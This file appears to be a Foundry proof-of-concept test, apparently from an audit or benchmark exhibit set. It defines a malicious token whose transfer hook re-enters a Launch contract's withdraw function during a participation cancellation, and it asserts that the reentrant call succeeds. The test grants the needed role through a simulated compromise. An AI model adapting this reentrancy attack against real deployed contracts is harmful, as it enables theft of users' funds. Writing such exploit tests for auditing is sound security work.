// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.22;

import "./ExhibitHarness.sol";
import {Launch} from "../../src/Launch.sol";
import {
    CancelParticipationRequest,
    CurrencyConfig,
    LaunchGroupSettings,
    LaunchGroupStatus,
    ParticipationRequest
} from "../../src/Types.sol";

contract MaliciousToken_441_L05_r2 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    uint256 public totalSupply;

    address public launch;
    uint256 public withdrawAmount;
    bool public armed;
    bool public callbackAttempted;
    bool public callbackSucceeded;

    function decimals() external pure returns (uint8) {
        return 18;
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        _transfer(msg.sender, to, amount);
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(allowance[from][msg.sender] >= amount, "allowance");
        allowance[from][msg.sender] -= amount;
        _transfer(from, to, amount);
        return true;
    }

    function arm(address _launch, uint256 _amount) external {
        launch = _launch;
        withdrawAmount = _amount;
        armed = true;
        callbackAttempted = false;
        callbackSucceeded = false;
    }

    function _transfer(address from, address to, uint256 amount) internal {
        require(balanceOf[from] >= amount, "balance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;

        if (armed && from == launch) {
            armed = false;
            callbackAttempted = true;
            try Launch(launch).withdraw(address(this), withdrawAmount) {
                callbackSucceeded = true;
            } catch {
                callbackSucceeded = false;
            }
        }
    }
}

contract Exploit_441_L05_r2 is ExhibitHarness {
    bytes32 constant WITHDRAWAL_ROLE = keccak256("WITHDRAWAL_ROLE");

    function exploit() internal override {
        MaliciousToken_441_L05_r2 malToken = new MaliciousToken_441_L05_r2();
        address attacker = vm.addr(0xA11CE);

        _attacker(attacker);
        _attacker(address(malToken));
        _protocol(address(launch));
        _measureToken(address(malToken));
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        bytes32 groupId = bytes32("malgroup");
        _createGroup(address(malToken), groupId);

        // Simulate compromised withdrawal role holder to isolate the reentrancy guard.
        vm.prank(testWithdrawalAddress);
        launch.grantRole(WITHDRAWAL_ROLE, address(malToken));

        malToken.mint(attacker, 2000 * 10 ** 18);
        bytes32 partId = _participate(malToken, groupId, attacker);

        malToken.arm(address(launch), 1000 * 10 ** 18);
        _cancel(groupId, partId, attacker);

        assertTrue(malToken.callbackAttempted(), "callback not attempted");
        assertTrue(malToken.callbackSucceeded(), "reentrant withdraw blocked");
    }

    function _createGroup(address token, bytes32 groupId) private {
        CurrencyConfig memory cfg = CurrencyConfig({tokenPriceBps: 1e18, isEnabled: true});
        LaunchGroupSettings memory settings = LaunchGroupSettings({
            finalizesAtParticipation: false,
            startsAt: block.timestamp,
            endsAt: block.timestamp + 1 days,
            maxTokenAllocation: 10000 * 10 ** 18,
            minTokenAmountPerUser: 500 * 10 ** 18,
            maxTokenAmountPerUser: 3000 * 10 ** 18,
            status: LaunchGroupStatus.ACTIVE
        });
        vm.prank(manager);
        launch.createLaunchGroup(groupId, token, cfg, settings);
    }

    function _participate(MaliciousToken_441_L05_r2 token, bytes32 groupId, address attacker)
        private
        returns (bytes32)
    {
        bytes32 partId = bytes32("part1");
        ParticipationRequest memory req = ParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: bytes32("user1"),
            userAddress: attacker,
            tokenAmount: 1000 * 10 ** 18,
            currency: address(token),
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        vm.startPrank(attacker);
        token.approve(address(launch), type(uint256).max);
        launch.participate(req, sig);
        vm.stopPrank();
        return partId;
    }

    function _cancel(bytes32 groupId, bytes32 partId, address attacker) private {
        CancelParticipationRequest memory req = CancelParticipationRequest({
            chainId: block.chainid,
            launchId: testLaunchId,
            launchGroupId: groupId,
            launchParticipationId: partId,
            userId: bytes32("user1"),
            userAddress: attacker,
            requestExpiresAt: block.timestamp + 1 hours
        });
        bytes memory sig = _sign(abi.encode(req));
        vm.prank(attacker);
        launch.cancelParticipation(req, sig);
    }

    function _sign(bytes memory encoded) private view returns (bytes memory) {
        bytes32 structHash = keccak256(encoded);
        bytes32 messageHash = keccak256(abi.encodePacked("\x19Ethereum Signed Message:\n32", structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(admin.privateKey, messageHash);
        return abi.encodePacked(r, s, v);
    }
}
